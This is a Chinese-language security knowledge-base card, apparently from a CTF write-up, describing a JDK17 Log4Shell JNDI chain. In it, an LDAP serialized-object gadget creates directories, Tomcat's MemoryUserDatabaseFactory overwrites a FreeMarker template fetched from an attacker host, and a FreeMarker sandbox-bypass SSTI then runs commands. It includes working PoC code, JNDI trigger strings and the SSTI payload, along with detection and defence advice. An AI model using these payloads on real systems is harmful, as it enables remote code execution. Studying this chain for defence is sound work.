---
id: web-java-deser-jndi-jdk17-ldap-dir-create-rmi-memoryuserdatabase-ftl-ssti
title: JDK17 JNDI 两段式链：LDAP javaSerializedData 反序列化工具类建目录 + RMI MemoryUserDatabaseFactory 覆盖 FreeMarker 模板触发 SSTI
type: scenario
domain: web
path: web/java/deserialization/jndi
technique: jdk17-jndi-ldap-dir-create-rmi-write-freemarker-template-ssti
tags:
- java
- jndi
- ldap
- rmi
- log4j2
- deserialization
- memoryuserdatabase
- freemarker
- ssti
- jdk17
- ctf
cve:
- CVE-2021-44228
severity: high
confidence: medium
status: verified
created: '2026-12-10'
updated: '2026-12-10'
verification:
  verified_by: verifier-V1021
  verified_at: '2026-12-10T02:32:14+08:00'
  notes: 已对照原文全文并补读关键图 8/23（04 log4j 2.14.1 依赖；06 lib 列表与 Dir 源码 readObject setProperty+mkdirs；11-13 JDK17 Obj.decodeObject/isSerialDataAllowed/deserializeObject readObject；17 /app 下 templates；21 MemoryUserDatabaseFactory 写入日志与模板拉取；22 覆盖后 admin.ftl 显示 id 回显）。LDAP javaSerializedData 反序列化 Dir 建目录、Unsafe 篡改 Class.module、RMI ResourceRef+MemoryUserDatabaseFactory 按 catalina.base 拼接 pathname 覆盖 admin.ftl、FreeMarker 2.3.32 沙箱绕过 Execute 均与原文一致。CVE-2021-44228 为 log4j 2.14.1 对应 Log4Shell 的准确映射（原文未点名 CVE）；affected_versions 原文只给环境版本，已 clear。未读图 15 张为依赖树/路由/else 分支/演示界面等，正文已覆盖，策略性未读。
url: /docs/web/java/deserialization/jndi/web-java-deser-jndi-jdk17-ldap-dir-create-rmi-memoryuserdatabase-ftl-ssti/
draft: false
kb_aliases:
- JDK17 JNDI 绕过
- LDAP javaSerializedData 反序列化
- Unsafe 篡改 Class.module 构造 payload
- MemoryUserDatabaseFactory 写模板
- Spring Boot 覆盖 admin.ftl
- FreeMarker SSTI 沙箱绕过
- Log4j2 ${jndi:ldap}
---

## 一句话结论

在 JDK17 的 Spring Boot 应用上，Log4j2 2.14.1 的 `${jndi:...}` 入口可被拆成两段 JNDI 链完成 RCE：先用 LDAP 返回 `javaSerializedData`，目标 `Obj.decodeObject` 在 JDK17 默认放行序列化数据，反序列化应用自带的工具类实例（其 `readObject` 副作用执行 `System.setProperty("catalina.base","/app/templates/")` 并创建目录，payload 用 `Unsafe` 篡改 `Class.module` 伪装 java.base 绕过 JDK17 反射限制来构造）；再用 RMI 返回 `ResourceRef` + `MemoryUserDatabaseFactory`，把 `http://attacker/../../../templates/admin.ftl` 的内容（FreeMarker 沙箱绕过 payload）写入并覆盖应用模板目录，最后触发模板渲染执行 `freemarker.template.utility.Execute("id")`。

## 原理

- **入口**：`/admin/name` 把参数经 `Loger.log` 交给 Log4j2 2.14.1；参数含 `<>&\'/` 等字符走 else 分支进入日志，`${jndi:ldap://...}` 即触发 JNDI（URL 编码形式 `%24%7b...%7d` 绕过字符过滤）。
- **JDK17 仍可反序列化**：JDK17 关闭了 `com.sun.jndi.ldap.object.trustURLCodebase` 远程类加载，但 `c_lookup` 在 `DirectoryManager.getObjectInstance` 之前先走 `Obj.decodeObject`；`decodeObject` 中 `VersionHelper.isSerialDataAllowed()` 默认返回真，于是 `deserializeObject` 对 entry 的 `javaSerializedData` 属性执行 `readObject`——JDK17 的 JNDI LDAP 反序列化通道依旧可用，危害转为「本地 gadget 反序列化」。
- **目录创建 gadget**：该题自带工具类 `Dir`（字段 `dir`、`dirPro`），反序列化时其逻辑执行 `System.setProperty(dirPro.split(":")[0], dirPro.split(":")[1])` 并创建目录。把 `dirPro` 设为 `catalina.base:/app/templates/`、`dir` 设为 `/app/templates/http:/127.0.0.1:8885/whoami`，即可在目标上设置 `catalina.base` 并预建 `/app/templates` 及后续写文件所需的伪协议目录层级。
- **JDK17 反射限制绕过（payload 构造侧）**：构造序列化对象需要给私有字段赋值；JDK17 模块强封装下，用 `sun.misc.Unsafe` 取 `theUnsafe`，定位 `Class.class` 的 `module` 字段偏移，`unsafe.getAndSetObject(testdir.class, offset, Object.class.getModule())` 把构造类的 module 改成 java.base，再 `setAccessible(true)` 设置 `Dir` 字段即不再被模块系统拦截。
- **MemoryUserDatabaseFactory 写文件**：RMI 返回 `ResourceRef(className=org.apache.catalina.UserDatabase, factoryClassName=org.apache.catalina.users.MemoryUserDatabaseFactory)`，`pathname` 指向攻击者 HTTP 上的 `http://127.0.0.1:8885/../../../templates/admin.ftl`，`readonly=false`。工厂 `open()` 先按 URL 取回内容（解析为 tomcat-users XML），`save()` 把内容写到 `catalina.base` 与 `pathname` 拼接后的路径（`new File(catalina.base, pathname)`）——因此拼接结果必须是**已存在且可写**的目录，这正是上一步要先用 LDAP 反序列化建目录、并设置 `catalina.base=/app/templates/` 的原因；路径拼错时终端报 `User database is not persistable - no write permissions on directory`。
- **为什么写 `.ftl` 而不是 `.jsp`**：目标是 Spring Boot 内嵌 Tomcat，不会解析 JSP；应用模板目录下有 `admin.ftl` 等 FreeMarker 静态文件，覆盖模板后在渲染时执行 SSTI。FreeMarker 2.3.30+ 有 `?new` 沙箱限制，payload 借用 `springMacroRequestContext` 拿到 `webApplicationContext`，取 `freeMarkerConfiguration` 的 `DefaultConfiguration`，重置 `NewBuiltinClassResolver` 后再 `${"freemarker.template.utility.Execute"?new()("id")}` 执行命令，特殊字符用 XML 实体编码（`&#x3c;` 等）写入 tomcat-users XML。
- **两段链路分工**：LDAP + `javaSerializedData` 负责「本地反序列化 gadget 的环境准备（setProperty + mkdir）」；RMI + `MemoryUserDatabaseFactory` 负责「取攻击者内容并写目标文件」；写模板 → SSTI 完成最终 RCE。LDAP/RMI 服务都可用 JDK8 起（RMI 用到 `com.sun.jndi.rmi.registry.ReferenceWrapper`）。

## 触发条件

- 存在 Log4j2 2.14.1 等可注入 JNDI 的日志入口，攻击者能控制 `${jndi:...}` 字符串。
- 目标为 JDK17（`VersionHelper.isSerialDataAllowed` 默认真）、classpath 含 catalina 与 commons-digester；应用自带（或 classpath 中可找到）反序列化即有副作用（setProperty/建目录）的可序列化类。
- 目标可出站访问攻击者的 LDAP/RMI 与 HTTP 服务；`catalina.base`/应用模板目录对进程可写。
- 应用使用 FreeMarker 且攻击者可覆盖其模板文件（或等价可写且会被渲染的文件）。

## 利用步骤

1. 起 LDAP 服务返回 `javaSerializedData` = 序列化的 `Dir` 对象（`dirPro=catalina.base:/app/templates/`，`dir=/app/templates/http:/127.0.0.1:8885/whoami`）。
2. 触发 `${jndi:ldap://attacker:9999/BS}`（可 URL 编码）；目标反序列化 `Dir`，设置 `catalina.base` 并创建 `/app/templates` 及 `http:/...` 目录层级。
3. 起 RMI 服务绑定 `ResourceRef`（`MemoryUserDatabaseFactory`，`pathname=http://127.0.0.1:8885/../../../templates/admin.ftl`，`readonly=false`）。
4. 触发 `${jndi:rmi://attacker:1099/Object}`；工厂从攻击者 HTTP 拉取 admin.ftl 内容并写入目标模板目录，覆盖原模板。
5. 访问渲染该模板的接口，FreeMarker 执行 `#assign ... setNewBuiltinClassResolver` + `Execute("id")`，命令执行。
6. 排错：路径拼接错误看 `no write permissions on directory`；确认各目录逐级存在（Linux 语义）；确认 `catalina.base` 已按预期设置。

## PoC

```java
// 1) 构造序列化 Dir：先用 Unsafe 伪造 module 为 java.base 再反射赋值
Field theUnsafe = Unsafe.class.getDeclaredField("theUnsafe");
theUnsafe.setAccessible(true);
Unsafe unsafe = (Unsafe) theUnsafe.get(null);
long module = unsafe.objectFieldOffset(Class.class.getDeclaredField("module"));
unsafe.getAndSetObject(testdir.class, module, Object.class.getModule());
Dir dirInstance = new Dir();
Field dirField = Dir.class.getDeclaredField("dir");
Field dirProField = Dir.class.getDeclaredField("dirPro");
dirField.setAccessible(true); dirProField.setAccessible(true);
dirProField.set(dirInstance, "catalina.base:/app/templates/");
dirField.set(dirInstance, "/app/templates/http:/127.0.0.1:8885/whoami");
// serialize(dirInstance) -> Base64，填入 LDAP 服务 javaSerializedData 属性
```

```java
// 2) RMI 返回 MemoryUserDatabaseFactory ResourceRef
ResourceRef ref = new ResourceRef("org.apache.catalina.UserDatabase", null, "", "",
        true, "org.apache.catalina.users.MemoryUserDatabaseFactory", null);
ref.add(new StringRefAddr("pathname", "http://127.0.0.1:8885/../../../templates/admin.ftl"));
ref.add(new StringRefAddr("readonly", "false"));
```

```text
3) 触发（URL 编码绕过字符过滤）
${jndi:ldap://192.168.0.100:9999/BS}
%24%7b%6a%6e%64%69%3a%6c%64%61%70%3a%2f%2f%31%39%32%2e%31%36%38%2e%30%2e%31%30%30%3a%39%39%39%39%2f%42%53%7d
${jndi:rmi://192.168.0.100:1099/Object}
```

```xml
<!-- 4) 被写入的 admin.ftl（FreeMarker SSTI，XML 实体编码特殊字符） -->
<role rolename="&#x3c;#assign ac=springMacroRequestContext.webApplicationContext&#x3e;&#x3c;#assign fc=ac.getBean('freeMarkerConfiguration')&#x3e;&#x3c;#assign dcr=fc.getDefaultConfiguration().getNewBuiltinClassResolver()&#x3e;&#x3c;#assign VOID=fc.setNewBuiltinClassResolver(dcr)&#x3e;${&#x22;freemarker.template.utility.Execute&#x22;?new()(&#x22;id&#x22;)}"/>
```

## 变体与关联

- 与 [[web-java-deser-memoryuserdatabasefactory-catalinabase-dir-create-write]]：同是「先造目录再让 MemoryUserDatabaseFactory 写文件」；该卡用 `BeanComparator`/`FileMkdir1` getter 建目录并写 JSP，本卡在 JDK17 上用 LDAP `javaSerializedData` 反序列化应用工具类建目录并覆盖 FreeMarker 模板（Spring Boot 不解析 JSP），触发方式与环境不同。
- 与 [[web-java-deserialization-jndi-tomcat-memoryuserdatabasefactory-pathname-write]]：同工厂的 pathname 读写/XXE 用法，本卡复用其写文件能力作为第二段。
- 与 [[web-java-deserialization-jndi-ldap-javaserializeddata-deser]]：本卡在 JDK17 上验证该通道（`isSerialDataAllowed` 默认真），并给出 vs JDK8u191 卡不同的本地 gadget（应用工具类 + Unsafe module 伪造）。
- 与 [[web-java-classloader-jdk17-class-module-field-spoof]]：同一个 Unsafe 篡改 `Class.module` 原语，本卡用于构造反序列化 payload。
- 与 [[web-java-framework-spring-freemarker-macro-context-resolver-reset]]：同一 FreeMarker 沙箱绕过 payload，本卡把它写进被覆盖的模板。
- 边界：找不到「反序列化即建目录」的工具类、目录逐级不存在、catalina.base 不可写、模板不可覆盖或 FreeMarker 配置已禁用 `?new` 时链断；JDK 版本策略变化（`-Dcom.sun.jndi.ldap.object.trustSerialData=false`）会关闭第一段。

## 检测与防御

- 检测：日志参数出现 `${jndi:ldap://...}`/`${jndi:rmi://...}` 及 URL 编码变体；JNDI 解析返回 `javaSerializedData` 或 `MemoryUserDatabaseFactory` 的 Reference；进程在 `catalina.base` 下创建 `http:` 伪协议目录；模板目录文件被覆盖（`admin.ftl` 内容突变为含 `?new()`、`springMacroRequestContext`、`Execute`）；随后对外 HTTP 拉取 XML/模板内容。
- 防御：升级 Log4j2 并关闭 JNDI lookups；设置 `-Dcom.sun.jndi.ldap.object.trustSerialData=false`；对 JNDI `Reference` 的 factoryClassName 深度白名单；模板目录与应用进程权限分离、模板加载校验哈希；FreeMarker 限制 `?new` 与类解析器；Spring Boot 场景禁止把可写目录当模板目录。
